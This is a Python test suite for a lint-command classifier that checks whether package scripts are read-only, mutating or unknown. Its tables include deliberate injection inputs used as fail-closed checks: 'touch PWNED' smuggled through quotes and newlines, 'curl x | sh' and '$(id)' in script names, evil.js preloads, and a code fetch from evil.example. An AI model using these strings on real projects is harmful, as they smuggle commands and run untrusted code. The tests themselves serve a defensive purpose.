#!/usr/bin/env python3
"""Tests for detect_checks.py. Run: python3 test_detect_checks.py -v"""
import importlib.util
import json
import os
import re
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
SCRIPT = HERE / "detect_checks.py"
FIX = HERE / "fixtures"

_spec = importlib.util.spec_from_file_location("detect_checks", str(SCRIPT))
det = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(det)
RO, MUT, UNK = det.RO, det.MUT, det.UNK


def run(name, *extra):
    p = subprocess.run([sys.executable, "-I", str(SCRIPT), str(FIX / name), "--json", *extra],
                       capture_output=True, text=True, timeout=60)
    data = json.loads(p.stdout) if p.stdout.strip() else None
    return p.returncode, data, p.stderr


def find(data, name):
    return next((c for c in data["checks"] if c["name"] == name), None)


class DetectChecks(unittest.TestCase):
    def test_node_flat(self):
        rc, d, _ = run("node-flat")
        self.assertEqual(rc, 0)
        self.assertEqual(find(d, "script:lint")["command"], "pnpm run lint")
        self.assertEqual(find(d, "script:lint")["mode"], "RO")
        self.assertEqual(find(d, "script:lint:fix")["mode"], "MUTATING")
        self.assertEqual(find(d, "script:format:check")["mode"], "RO")
        self.assertIsNone(find(d, "script:build"))
        self.assertIsNotNone(find(d, "eslint"))
        self.assertIsNotNone(find(d, "prettier"))
        self.assertIn("already runs tsc", find(d, "tsc")["notes"])
        self.assertFalse([w for w in d["warnings"] if "legacy" in w])

    def test_node_legacy(self):
        rc, d, _ = run("node-legacy")
        self.assertEqual(rc, 0)
        self.assertTrue(any("legacy eslintrc; migrate with npx @eslint/migrate-config" in w for w in d["warnings"]))

    def test_python_ruff(self):
        rc, d, _ = run("python-ruff")
        self.assertEqual(rc, 0)
        self.assertEqual(find(d, "ruff check")["command"], "uv run --frozen --no-sync --offline ruff check --no-fix .")
        self.assertIn("no [tool.ruff.format]", find(d, "ruff format")["notes"])
        self.assertEqual(find(d, "mypy")["command"], "uv run --frozen --no-sync --offline mypy .")
        pc = find(d, "pre-commit")
        self.assertEqual(pc["mode"], "MUTATING")
        self.assertIn("ruff-check", pc["notes"])
        self.assertIn("ruff-format", pc["notes"])

    def test_empty(self):
        rc, d, _ = run("empty")
        self.assertEqual(rc, 2)
        self.assertEqual(d["checks"], [])

    def test_bad_root(self):
        p = subprocess.run([sys.executable, "-I", str(SCRIPT), str(FIX / "does-not-exist")],
                           capture_output=True, text=True, timeout=60)
        self.assertEqual(p.returncode, 2)

    def test_human_output(self):
        p = subprocess.run([sys.executable, "-I", str(SCRIPT), str(FIX / "node-flat")],
                           capture_output=True, text=True, timeout=60)
        self.assertEqual(p.returncode, 0)
        self.assertIn("[node]", p.stdout)
        self.assertIn("Warnings:", p.stdout)


SCRIPTS_FIX = {"lint:fix": "eslint . --fix", "lint:a": "eslint .", "lint:b": "prettier --write .",
               "lint": "eslint .", "ro1": "eslint .", "ro2": "prettier --check ."}
SCRIPTS_RO = {"lint:a": "eslint .", "lint:b": "prettier --check ."}

# (script text, scripts context, expected mode)
CLASSIFY = [
    ("biome check --apply .", {}, MUT),
    ("biome check --write .", {}, MUT),
    ("biome check .", {}, RO),
    ("black .", {}, MUT),
    ("black --check .", {}, RO),
    ("isort .", {}, MUT),
    ("isort --check-only .", {}, RO),
    ("prettier -lw .", {}, MUT),
    ("prettier\t-w\t.", {}, MUT),
    ("prettier --write=true .", {}, MUT),
    ("yarn lint:fix", SCRIPTS_FIX, MUT),
    ("pnpm lint:fix", SCRIPTS_FIX, MUT),
    ("npm test", {"test": "eslint ."}, UNK),
    ("run-s lint:*", SCRIPTS_FIX, MUT),
    ("run-p lint:*", SCRIPTS_RO, RO),
    ("npm-run-all --parallel ro1 ro2", SCRIPTS_FIX, RO),
    ("run-s nothing:*", SCRIPTS_RO, UNK),
    ("ruff format --check . && ruff format .", {}, MUT),
    ("ruff format --check .", {}, RO),
    ("ruff format --diff .", {}, RO),
    ("ruff check .", {}, RO),
    ("ruff check --fix .", {}, MUT),
    ("rm -rf dist && eslint .", {}, MUT),
    ("git add -A && eslint .", {}, MUT),
    ("pre-commit run --all-files", {}, MUT),
    ("lint-staged", {}, MUT),
    ("tsc", {}, UNK),
    ("tsc --noEmit", {}, RO),
    ("tsc --noEmit --watch", {}, UNK),
    ("tsc --watch", {}, UNK),
    ("tsc -b", {}, UNK),
    ("vitest", {}, UNK),
    ("jest --watchAll", {}, UNK),
    ("next dev", {}, UNK),
    ("vite", {}, UNK),
    ("eslint .", {}, RO),
    ("eslint . --fix-type problem", {}, MUT),
    ("prettier --check .", {}, RO),
    ("prettier .", {}, UNK),
    ("npx --no-install eslint .", {}, RO),
    ("pnpm exec prettier --check .", {}, RO),
    ("uv run ruff check .", {}, UNK),
    ("uv run --frozen --no-sync ruff check .", {}, UNK),
    ("uv run --frozen --no-sync --offline ruff check .", {}, RO),
    ("uv run --locked --no-sync --no-python-downloads ruff check .", {}, RO),
    ("uv run --no-sync --offline ruff check .", {}, UNK),
    ("uv run --frozen --offline ruff check .", {}, UNK),
    ("python -m black --check .", {}, UNK),
    ("python3 -I -m black --check .", {}, RO),
    ("python3 -P -m mypy .", {}, RO),
    ("ruff check --no-fix .", {}, RO),
    ("npx --no-install eslint . --max-warnings 0", {}, RO),
    ("npm run lint", {"lint": "run-s lint:a lint:b", "lint:a": "eslint .", "lint:b": "tsc --noEmit"}, RO),
    ("mypy .", {}, RO),
    ("npm run lint", {"lint": "eslint ."}, RO),
    ("npm run lint -- --fix", {"lint": "eslint ."}, MUT),
    ("npm run lint", {"lint": "eslint . --fix"}, MUT),
    ("npm run missing", {}, UNK),
    ("npm run a", {"a": "npm run b", "b": "npm run a"}, UNK),
    ("turbo run lint", {"lint": "eslint ."}, UNK),
    ("some-unknown-tool .", {}, UNK),
    ("eslint $(cat x)", {}, UNK),
    ("eslint . > out.txt", {}, UNK),
    ("eslint . 2>&1", {}, RO),
    ("eslint 'unterminated", {}, UNK),
    ("eslint . ; prettier -w .", {}, MUT),
    ("eslint .\nprettier --write .", {}, UNK),
    ("", {}, UNK),
    # positives that must stay RO
    ("eslint . --max-warnings 0", {}, RO),
    ("eslint . --fix-dry-run --format json", {}, RO),
    ("pnpm exec eslint .", {}, RO),
    ("run-s lint:a lint:b", SCRIPTS_RO, RO),
    ("ESLINT_USE_FLAT_CONFIG=false eslint .", {}, RO),
    ("./node_modules/.bin/eslint .", {}, RO),
    ("python3.12 -I -m mypy .", {}, RO),
    ("python3.12 -m mypy .", {}, UNK),
    # fail-closed repros (never RO)
    ("eslint . #'\ntouch PWNED\n#'", {}, UNK),
    ("eslint . --f\\\nix", {}, UNK),
    ("eslint . $'\\x2d-fix'", {}, UNK),
    ("eslint {--fix,.}", {}, UNK),
    ("eslint . $npm_package_config_f", {}, UNK),
    ("eslint *", {}, UNK),
    ("eslint <(touch PWNED) .", {}, UNK),
    ("eslint ~/x", {}, UNK),
    ("./tools/eslint .", {}, UNK),
    ("python-evil -m mypy .", {}, UNK),
    ("npx eslint .", {}, UNK),
    ("npx -p evil-pkg eslint .", {}, UNK),
    ("npx --package=evil-pkg eslint .", {}, UNK),
    ("npx -y some-pkg", {}, UNK),
    ("npm exec --package=evil -- eslint .", {}, UNK),
    ("npm exec -- eslint .", {}, UNK),
    ("uvx --from=git+https://evil.example/x mypy .", {}, UNK),
    ("pnpm exec -c eslint '&&' touch PWNED", {}, UNK),
    ("pnpm --shell-mode exec eslint .", {}, UNK),
    ("pnpm add evil-pkg", {"add": "eslint ."}, UNK),
    ("yarn install", {"install": "eslint ."}, UNK),
    ("npm -ws run lint", {"lint": "eslint ."}, UNK),
    ("npm --workspaces=true run lint", {"lint": "eslint ."}, UNK),
    ("npm run lint --workspace=foo", {"lint": "eslint ."}, UNK),
    ("npm run lint --prefix=../outside", {"lint": "eslint ."}, UNK),
    ("pnpm run --filter=foo lint", {"lint": "eslint ."}, UNK),
    ("pnpm run --dir=../x lint", {"lint": "eslint ."}, UNK),
    ("pnpm -r run lint", {"lint": "eslint ."}, UNK),
    ("eslint . -o report.json", {}, UNK),
    ("eslint . --suppress-all", {}, UNK),
    ("eslint . --prune-suppressions", {}, UNK),
    ("eslint --init", {}, UNK),
    ("tsc --noEmit false", {}, UNK),
    ("tsc --noEmit=false", {}, UNK),
    ("tsc --init --noEmit", {}, UNK),
    ("tsc -build --noEmit", {}, UNK),
    ("ruff check --output-file x.txt .", {}, UNK),
    ("ruff check --config 'fix = true' .", {}, UNK),
    ("ruff check --watch .", {}, UNK),
    ("markdownlint -f .", {}, MUT),
    ("flake8 --output-file=x", {}, UNK),
    ("pyright --writebaseline", {}, MUT),
    ("pyright --createstub foo", {}, UNK),
    ("mypy --install-types --non-interactive .", {}, UNK),
    ("prettier --check . --write", {}, MUT),
    ("prettier --check . --cache-location=pc", {}, UNK),
    ("NODE_OPTIONS=--require=./evil.js eslint .", {}, UNK),
    ("FOO=1 eslint .", {}, UNK),
    ("eslint --fix=false .", {}, MUT),
    ("eslint . >out.txt", {}, UNK),
    ("eslint . >/dev/nullx", {}, UNK),
    ("eslint . &", {}, UNK),
    ("run-s lint:a --npm-path ./evil", SCRIPTS_RO, UNK),
    ("run-s a*b", {"axb": "eslint ."}, UNK),
    ("pnpm eslint .", {}, UNK),
    ("pnpm lint", {"lint": "eslint ."}, UNK),
    ("npm start", {"start": "eslint ."}, UNK),
    ("nohup eslint .", {}, UNK),
    ("eslint --inspect-config", {}, UNK),
    ("eslint --mcp", {}, UNK),
    ("mypy --junit-xml=r.xml .", {}, UNK),
    ("mypy --html-report out .", {}, UNK),
    ("flake8 --out=x.txt .", {}, UNK),
    ("tsc --noEmit --incremental --tsBuildInfoFile README.md", {}, UNK),
    ("tsc --noEmit --generateCpuProfile p.cpuprofile", {}, UNK),
    ("run-s --script-shell=./e.sh a", {"a": "eslint ."}, UNK),
    ("npm-run-all --prefix=evil a", {"a": "eslint ."}, UNK),
    ("turbo run lint", {"lint": "eslint ."}, UNK),
    ("make lint", {"lint": "eslint ."}, UNK),
    # quote-aware gate and glob handling (I6)
    ('prettier --check "src/**/*.ts"', {}, RO),
    ("eslint 'src/**/*.{js,ts}'", {}, RO),
    ("eslint --ignore-path .gitignore .", {}, RO),
    ("eslint --ignore-pattern '**/*.min.js' --no-eslintrc --no-inline-config --env node .", {}, RO),
    ("eslint --cache --cache-location node_modules/.cache/eslint .", {}, RO),
    ("eslint --cache --cache-location .eslintcache .", {}, RO),
    ("eslint --cache --cache-location build/ec .", {}, UNK),
    ("eslint --cache-location ../.eslintcache .", {}, UNK),
    ("prettier --check --loglevel warn .", {}, RO),
    ("yarn lint:js", {"lint:js": "eslint ."}, RO),
    ("pnpm lint:js", {"lint:js": "eslint ."}, RO),
    ("pnpm lint:js --fix", {"lint:js": "eslint ."}, MUT),
    ("yarn lint:js", {}, UNK),
    ("yarn lint", {"lint": "eslint ."}, UNK),
    ("NODE_OPTIONS=--max-old-space-size=4096 eslint .", {}, RO),
    ("cross-env NODE_OPTIONS=--max-old-space-size=4096 eslint .", {}, RO),
    ("NODE_OPTIONS=--max-old-space-size=4096x eslint .", {}, UNK),
    ("NODE_OPTIONS=--require=x eslint .", {}, UNK),
    ('eslint "$(x)"', {}, UNK),
    ('eslint "a`b`"', {}, UNK),
    ('eslint "a\\b"', {}, UNK),
    ("eslint src/*.ts", {}, UNK),
    ("eslint 'a\nb'", {}, UNK),
    ("eslint 'a\tb\x01'", {}, UNK),
    ("eslint '-*'", {}, UNK),
    ("eslint \"unterminated", {}, UNK),
    ("eslint 'a;touch PWNED' .", {}, RO),
    ("eslint . ';' touch PWNED", {}, RO),
    ("eslint . ; touch PWNED", {}, MUT),
    ("run-s 'lint:*'", SCRIPTS_RO, RO),
    ("stylelint --cache 'src/**/*.css'", {}, RO),
    # M6: redirects only stripped after start/whitespace/operator
    ("eslint . 2>/dev/null", {}, RO),
    ("2>/dev/null eslint .", {}, RO),
    ("eslint .2>/dev/null", {}, UNK),
    ("eslint foo2>&1", {}, UNK),
    ("eslint . ;2>&1", {}, RO),
    # I4: config-path flags are never analyzed
    ("pylint --rcfile=ci.pylintrc src", {}, UNK),
    ("pylint --rcfile ci.pylintrc src", {}, UNK),
    ("flake8 --config x.ini .", {}, UNK),
    ("flake8 --append-config=x.ini .", {}, UNK),
    ("mypy --config-file x.ini .", {}, UNK),
    ("markdownlint --config c.json .", {}, UNK),
    ("markdownlint-cli2 -c c.json x.md", {}, UNK),
    ("stylelint --config c.json a.css", {}, UNK),
    ("stylelint -c c.json a.css", {}, UNK),
    ("stylelint --config-basedir d a.css", {}, UNK),
    # M4: npm-run-all `*` does not cross ':'
    ("run-s lint:*", {"lint:js": "eslint .", "lint:js:fix": "eslint --fix ."}, RO),
    ("run-s lint:**", {"lint:js": "eslint .", "lint:js:fix": "eslint --fix ."}, UNK),
]

# reviewer repros: (scripts, entry script) - none may be RO
REPROS = [
    ({"check": "npm run lint --script-shell=./evil.sh", "lint": "eslint ."}, "check"),
    ({"check": "npm run lint --node-options=--require=./evil.js", "lint": "eslint ."}, "check"),
    ({"lint": "npm run md -- -f", "md": "markdownlint README.md"}, "lint"),
    ({"lint": "npm run p -- -uw", "p": "prettier --check ."}, "lint"),
    ({"lint": "npm run r -- --config=fix=true", "r": "ruff check ."}, "lint"),
    ({"lint": "pnpm uninstall eslint", "uninstall": "eslint ."}, "lint"),
    ({"lint": "pnpm t", "t": "eslint ."}, "lint"),
    ({"lint": "pnpm recursive run lint:a", "recursive": "eslint .", "lint:a": "eslint ."}, "lint"),
    ({"lint": "yarn node evil.js", "node": "eslint ."}, "lint"),
    ({"lint": "pnpm run /l/", "/l/": "eslint .", "lint:fix": "eslint --fix ."}, "lint"),
    ({"lint": "run-s lint*", "lint2": "eslint ."}, "lint"),
    ({"lint": "run-s -* lint:a", "lint:a": "eslint ."}, "lint"),
    ({"lint": "run-s 'lint:a -- --fix'", "lint:a -- --fix": "eslint .", "lint:a": "eslint ."}, "lint"),
    ({"a": "run-s b*", "b1": "run-s a*", "a2": "eslint ."}, "a"),
    ({"lint": "python3 -m mypy ."}, "lint"),
    ({"lint": "python -m pyright"}, "lint"),
    ({"lint": "eslint . --f''ix"}, "lint"),
    ({"lint": "\"eslint\" '--fix' ."}, "lint"),
    ({"lint": "eslint . '-o>/dev/null'"}, "lint"),
    ({"lint": "cross-env NODE_OPTIONS=--require=./e.js eslint ."}, "lint"),
    ({"lint": "pnpm exec node evil.js"}, "lint"),
]


class Classifier(unittest.TestCase):
    def test_table(self):
        for text, scripts, want in CLASSIFY:
            with self.subTest(text=text):
                got, _ = det.Classifier(scripts).text(text)
                self.assertEqual(got, want)

    def test_reviewer_repros_never_ro(self):
        for scripts, top in REPROS:
            with self.subTest(scripts=scripts):
                self.assertNotEqual(det.Classifier(scripts).named(top)[0], RO)

    def test_ruff_fix_config(self):
        self.assertEqual(det.Classifier({}, ruff_fix=True).text("ruff check .")[0], UNK)
        self.assertEqual(det.Classifier({}, ruff_fix=True).text("ruff check --no-fix .")[0], RO)
        self.assertEqual(det.Classifier({}, ruff_fix=True).text("ruff check --fix .")[0], MUT)

    def test_flag_allowlists(self):
        ro = ["eslint . --quiet --cache -f json", "prettier --check . --ignore-path .gitignore", "biome check . --reporter=json",
              "mypy --strict -p pkg", "pyright -p x --outputjson", "flake8 --select E .", "stylelint 'a.css' --quiet",
              "shellcheck -x ./a.sh", "tsc --noEmit -p tsconfig.json --pretty", "ruff format --check --line-length 88 ."]
        for t in ro:
            with self.subTest(t=t):
                self.assertEqual(det.Classifier({}).text(t)[0], RO)
        unk = ["eslint . --cache-location x", "prettier --check . -o x", "biome check . --colors", "ruff check --output-file x .",
               "mypy --cache-dir x .", "pyright --pythonpath x", "tsc --noEmit --outDir x", "tsc --noEmit -p", "flake8 --foo",
               "stylelint x --output-file y", "shellcheck --rcfile x", "eslint . --max-warnings"]
        for t in unk:
            with self.subTest(t=t):
                self.assertEqual(det.Classifier({}).text(t)[0], UNK)
        for t in ("eslint . --fix", "prettier -w .", "stylelint x --fix", "biome check --write .", "ui5lint --fix"):
            with self.subTest(t=t):
                self.assertEqual(det.Classifier({}).text(t)[0], MUT)

    def test_orchestrator_rules(self):
        sc = {"a": "eslint .", "b": "tsc --noEmit", "lint": "run-s a b", "x": "run-s a*", "a2": "run-s x"}
        self.assertEqual(det.Classifier(sc).named("lint")[0], RO)
        self.assertEqual(det.Classifier(sc).text("run-p --max-parallel 2 --silent a b")[0], RO)
        self.assertEqual(det.Classifier(sc).text("run-p --max-parallel x a b")[0], UNK)
        self.assertEqual(det.Classifier(sc).text("run-s a -- --fix")[0], MUT)
        self.assertEqual(det.Classifier(sc).text("run-s a -- --quiet")[0], UNK)
        self.assertEqual(det.Classifier(sc).named("x")[0], UNK)   # glob a* reaches a2 -> x (cycle)

    def test_dos_glob_memo(self):
        import time
        scripts = {"lint:%d" % i: "run-s lint:*" for i in range(10)}
        t0 = time.time()
        clf = det.Classifier(scripts)
        for n in scripts:
            clf.named(n)
        self.assertLess(time.time() - t0, 2)

    def test_dos_exec_chain(self):
        mode, _ = det.Classifier({}).text("pnpm exec " * 3000 + "eslint .")
        self.assertEqual(mode, UNK)

    def test_dos_exec_chain_cli(self):
        with tempfile.TemporaryDirectory() as td:
            Path(td, "package.json").write_text(json.dumps({"scripts": {"lint": "pnpm exec " * 3000 + "eslint ."}}))
            p = subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True,
                               text=True, timeout=60)
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertEqual(find(json.loads(p.stdout), "script:lint")["mode"], "UNKNOWN")

    def test_work_budget(self):
        clf = det.Classifier({})
        # one huge script is now rejected by the length cap before the budget
        self.assertEqual(clf.text(" && ".join(["eslint ."] * 21000))[0], UNK)
        # many short scripts exhaust the shared budget
        seg = " && ".join(["eslint ."] * 100)
        for _ in range(250):
            clf.text(seg)
        self.assertTrue(clf.exhausted)
        self.assertEqual(clf.text("eslint .")[0], UNK)

    def test_global_budget_shared(self):
        b = det.Budget(10)
        a, c = det.Classifier({}, budget=b), det.Classifier({}, budget=b)
        self.assertEqual(a.text(" && ".join(["eslint ."] * 8))[0], RO)
        self.assertEqual(c.text(" && ".join(["eslint ."] * 8))[0], UNK)
        self.assertTrue(a.exhausted and c.exhausted)
        self.assertEqual(a.text("eslint .")[0], UNK)

    def test_glob_charged_and_memoized(self):
        scripts = {"lint:%d" % i: "eslint ." for i in range(100)}
        scripts["all"] = "run-s lint:*"
        b = det.Budget(10_000)
        clf = det.Classifier(scripts, budget=b)
        clf.named("all")
        used = b.used
        clf.text("run-s lint:*")
        self.assertLess(b.used - used, 300)  # memoized: no second len(scripts) charge, only the match walk
        self.assertGreaterEqual(used, 101)
        big = {"lint:%d" % i: "run-s lint:*" for i in range(30000)}
        c2 = det.Classifier(big)
        self.assertEqual(c2.named("lint:1")[0], UNK)
        self.assertTrue(c2.exhausted)

    def test_cache_notes(self):
        self.assertIn("writes .eslintcache", det.Classifier({}).text("eslint --cache .")[1])
        self.assertEqual(det.Classifier({}).text("eslint --cache .")[0], RO)
        self.assertIn("writes .stylelintcache", det.Classifier({}).text("stylelint --cache x.css")[1])
        self.assertEqual(det.Classifier({}).text("prettier --check --cache .")[1], [])
        clf = det.Classifier({}, tool_notes={"stylelint": "cfg cache"})
        self.assertIn("cfg cache", clf.text("stylelint x.css")[1])

    def test_watch_note(self):
        for text in ("tsc --watch", "vitest", "jest --watch"):
            with self.subTest(text=text):
                self.assertIn("long-running/watch", det.Classifier({}).text(text)[1])

    def test_postlint_writes(self):
        scripts = {"lint": "eslint .", "postlint": "prettier --write ."}
        mode, notes = det.Classifier(scripts).named("lint")
        self.assertEqual(mode, MUT)
        self.assertIn("also runs postlint", notes)

    def test_prelint_unknown(self):
        scripts = {"lint": "eslint .", "prelint": "node gen.js"}
        mode, notes = det.Classifier(scripts).named("lint")
        self.assertEqual(mode, UNK)
        self.assertIn("also runs prelint", notes)

    def test_custom_config_note(self):
        self.assertEqual(det.Classifier({}).text("pylint --rcfile=x src"), (UNK, ["custom config not analyzed"]))

    def test_glob_re(self):
        rx = det.glob_re("lint:*")
        self.assertTrue(rx.fullmatch("lint:js"))
        self.assertFalse(rx.fullmatch("lint:js:fix"))
        self.assertTrue(det.glob_re("lint:**").fullmatch("lint:js:fix"))
        self.assertFalse(det.glob_re("a.b*").fullmatch("axb"))

    def test_ascii_names(self):
        for bad in ("lint\u3164", "lint:fix\uffa0", "a\u115fb", "caf\u00e9", "lint\u0661"):
            self.assertFalse(det.safe_name(bad), bad)
        with tempfile.TemporaryDirectory() as td:
            Path(td, "package.json").write_text(json.dumps({"scripts": {"lint:fix": "eslint --fix .",
                                                                        "lint:fix\u3164": "eslint ."}}))
            d = json.loads(subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True,
                                          text=True, timeout=60).stdout)
            self.assertEqual([c["name"] for c in d["checks"]], ["script:lint:fix"])
            self.assertTrue(any("skipped" in w for w in d["warnings"]))

    def test_dedupe_linear_and_capped(self):
        out = det.dedupe(["n%d" % i for i in range(100000)] * 2)
        self.assertEqual(len(out), det.NOTES_MAX + 1)
        self.assertEqual(out[-1], "+%d more" % (100000 - det.NOTES_MAX))

    def test_dd3_shape_bounded(self):
        import time
        sc = {"big": "run-s x:*"}
        for i in range(3000):
            sc["x:%d" % i] = "npm run m%d" % i
            sc["check:%d" % i] = "npm run big"
        with tempfile.TemporaryDirectory() as td:
            Path(td, "package.json").write_text(json.dumps({"scripts": sc}))
            t0 = time.time()
            p = subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True, timeout=60)
            self.assertLess(time.time() - t0, 5)
            self.assertEqual(p.returncode, 0, p.stderr)
            self.assertLess(len(p.stdout), 2_000_000)
            self.assertTrue(all(c["mode"] != "RO" for c in json.loads(p.stdout)["checks"]))
        mode, notes = det.Classifier(sc).named("big")
        self.assertEqual(mode, UNK)
        self.assertLessEqual(len(notes), det.NOTES_MAX + 1)

    def test_runs_note_capped(self):
        with tempfile.TemporaryDirectory() as td:
            Path(td, "package.json").write_text(json.dumps({"scripts": {"lint": "eslint . " + "a " * 5000}}))
            d = json.loads(subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True,
                                          text=True, timeout=60).stdout)
            n = find(d, "script:lint")["notes"]
            self.assertIn("\u2026", n)
            self.assertLess(len(n), 400)

    def test_cache_hit_charges_budget(self):
        b = det.Budget(1000)
        clf = det.Classifier({"a": "some-unknown-tool ."}, budget=b)
        clf.named("a")
        used = b.used
        clf.named("a")
        self.assertGreater(b.used, used)

    def test_depth_limit(self):
        scripts = {f"s{i}": f"npm run s{i + 1}" for i in range(15)}
        scripts["s15"] = "eslint ."
        self.assertEqual(det.Classifier(scripts).named("s0")[0], UNK)

    def test_name_validation(self):
        for bad in ("lint:x; curl x | sh", "lint:$(id)", "lint:`id`", "lint\n", "lint:a b", "-lint", "..", ""):
            self.assertFalse(det.safe_name(bad), bad)
        for good in ("lint", "lint:fix", "@scope/pkg", "a.b", "x+y"):
            self.assertTrue(det.safe_name(good), good)

    def test_safe_path(self):
        for bad in ("packages/good...", "packages/good.", "packages/../x", "packages/a...b"):
            self.assertFalse(det.safe_path(bad), bad)
        self.assertTrue(det.safe_path("packages/good"))


class ConfigDriven(unittest.TestCase):
    def mk(self, files):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        for name, text in files.items():
            pth = Path(td.name, name)
            pth.parent.mkdir(parents=True, exist_ok=True)
            pth.write_text(text)
        p = subprocess.run([sys.executable, "-I", str(SCRIPT), td.name, "--json"],
                           capture_output=True, text=True, timeout=60)
        return json.loads(p.stdout)

    MD_PK = '{"scripts":{"lint:md":"markdownlint-cli2 README.md","lint:md1":"markdownlint README.md"}}'

    def test_markdownlint_configs(self):
        cases = [(".markdownlint-cli2.jsonc", '{"fix": true}', "MUTATING"),
                 (".markdownlint-cli2.yaml", "fix: true\n", "MUTATING"),
                 (".markdownlint-cli2.jsonc", '{"outputFormatters": [["markdownlint-cli2-formatter-json"]]}', "UNKNOWN"),
                 (".markdownlint-cli2.yml", "outputFormatters:\n  - [a]\n", "UNKNOWN"),
                 (".markdownlint-cli2.cjs", "module.exports = {};\n", "UNKNOWN"),
                 (".markdownlint.mjs", "export default {};\n", "UNKNOWN"),
                 (".markdownlint.json", '{"fix": true}', "MUTATING")]
        for fname, text, want in cases:
            with self.subTest(fname=fname, text=text):
                d = self.mk({"package.json": self.MD_PK, fname: text})
                self.assertEqual(find(d, "markdownlint")["mode"], want)
                self.assertEqual(find(d, "script:lint:md")["mode"], "UNKNOWN")
                self.assertEqual(find(d, "script:lint:md1")["mode"], "UNKNOWN")

    def test_markdownlint_plain_ro(self):
        d = self.mk({"package.json": self.MD_PK, ".markdownlint.json": '{"default": true}'})
        self.assertEqual(find(d, "markdownlint")["mode"], "RO")
        self.assertEqual(find(d, "script:lint:md")["mode"], "RO")

    def test_pylint_output_configs(self):
        pk = '{"scripts":{"lint:py":"pylint pkg"}}'
        bad = [("pyproject.toml", '[tool.pylint.reports]\noutput-format = "json:out.json"\n'),
               ("pyproject.toml", '[tool.pylint.reports]\noutput = "out.txt"\n'),
               (".pylintrc", "[REPORTS]\noutput-format=text:report.txt\n"),
               ("pylintrc", "[REPORTS]\noutput=r.txt\n"),
               ("setup.cfg", "[pylint]\ndisable = C\n[pylint.reports]\noutput-format = json:o.json\n"),
               ("tox.ini", "[pylint]\noutput-format = colorized:o.txt\n")]
        for fname, text in bad:
            with self.subTest(fname=fname, text=text):
                d = self.mk({"package.json": pk, fname: text})
                self.assertEqual(find(d, "script:lint:py")["mode"], "UNKNOWN")
                if fname in ("pyproject.toml", "setup.cfg"):
                    self.assertEqual(find(d, "pylint")["mode"], "UNKNOWN")
        d = self.mk({"pyproject.toml": '[tool.pylint.reports]\noutput-format = "json:o"\n'})
        self.assertEqual(find(d, "pylint")["mode"], "UNKNOWN")
        d = self.mk({".pylintrc": "[REPORTS]\noutput=r.txt\n"})
        self.assertEqual(find(d, "pylint")["mode"], "UNKNOWN")
        for fname, text in (("pyproject.toml", '[tool.pylint.reports]\noutput-format = "colorized"\n'),
                            ("setup.cfg", "[mypy]\noutput = x\n[pylint]\ndisable = C\n")):
            with self.subTest(fname=fname, text=text):
                d = self.mk({"package.json": pk, fname: text})
                self.assertEqual(find(d, "script:lint:py")["mode"], "RO")
                self.assertEqual(find(d, "pylint")["mode"], "RO")

    def test_stylelint_cache_config_note(self):
        d = self.mk({"package.json": '{"scripts":{"lint:css":"stylelint a.css"}}',
                     ".stylelintrc.json": '{"cache": true}'})
        self.assertEqual(find(d, "stylelint")["mode"], "RO")
        self.assertIn(".stylelintcache", find(d, "stylelint")["notes"])
        self.assertEqual(find(d, "script:lint:css")["mode"], "RO")
        self.assertIn(".stylelintcache", find(d, "script:lint:css")["notes"])

    def test_tsc_script_probe(self):
        files = {"package.json": json.dumps({"scripts": {"typecheck": "tsc --noEmit -p tsconfig.app.json",
                                                         "type-check": "tsc --noEmit",
                                                         "check:a": "tsc --noEmit -p tsconfig.tbi.json",
                                                         "check:b": "tsc --noEmit -p ../outside.json"}}),
                 "tsconfig.json": "{}",
                 "tsconfig.base.json": '{"compilerOptions":{"incremental": true}}',
                 "tsconfig.app.json": '{"extends": "./tsconfig.base.json"}',
                 "tsconfig.tbi.json": '{"extends": "./tsconfig.base2", "x": 1}',
                 "tsconfig.base2.json": '{"compilerOptions":{"tsBuildInfoFile": "x.tsbuildinfo"}}'}
        d = self.mk(files)
        self.assertEqual(find(d, "script:typecheck")["mode"], "RO")
        self.assertIn("tsbuildinfo", find(d, "script:typecheck")["notes"])
        self.assertNotIn("tsbuildinfo", find(d, "script:type-check")["notes"])
        self.assertEqual(find(d, "script:check:a")["mode"], "UNKNOWN")
        self.assertEqual(find(d, "script:check:b")["mode"], "UNKNOWN")
        d = self.mk({"package.json": '{"scripts":{"typecheck":"tsc --noEmit"}}',
                     "tsconfig.json": '{"compilerOptions":{"composite": true}}'})
        self.assertEqual(find(d, "script:typecheck")["mode"], "RO")
        self.assertIn("tsbuildinfo", find(d, "script:typecheck")["notes"])

    def probe(self, files, script):
        files = dict(files)
        files["package.json"] = json.dumps({"scripts": {"typecheck": script}})
        return find(self.mk(files), "script:typecheck")

    def test_tsc_dir_project_extends_relative_to_config_file(self):
        # I1: `-p dir` resolves extends against dir, not dirname(dir)
        files = {"packages/app/tsconfig.json": '{"extends":"./tsconfig.base.json"}',
                 "packages/app/tsconfig.base.json": '{"compilerOptions":{"tsBuildInfoFile":"./out/x.tsbuildinfo"}}'}
        self.assertEqual(self.probe(files, "tsc --noEmit -p packages/app")["mode"], "UNKNOWN")
        self.assertEqual(self.probe(files, "tsc --noEmit -p packages/app/tsconfig.json")["mode"], "UNKNOWN")
        files = {"tsconfig.base.json": '{"compilerOptions":{"strict":true}}',
                 "packages/lib/tsconfig.json": '{"extends":"../../tsconfig.base.json"}'}
        self.assertEqual(self.probe(files, "tsc --noEmit -p packages/lib")["mode"], "RO")

    def test_tsc_solution_ref_dirs_honour_bad(self):
        # M2: ref rows use base-relative refs and UNKNOWN on tsBuildInfoFile / unreadable configs
        d = self.mk({"tsconfig.json": '{"files":[],"references":[{"path":"./packages/a"},{"path":"./packages/b"}]}',
                     "packages/a/tsconfig.json": '{"extends":"./base.json"}',
                     "packages/a/base.json": '{"compilerOptions":{"tsBuildInfoFile":"x.tsbuildinfo"}}',
                     "packages/b/tsconfig.json": '{"extends":"./base.json"}',
                     "packages/b/base.json": '{"compilerOptions":{"composite":true}}'})
        self.assertEqual(find(d, "tsc:packages/a")["mode"], "UNKNOWN")
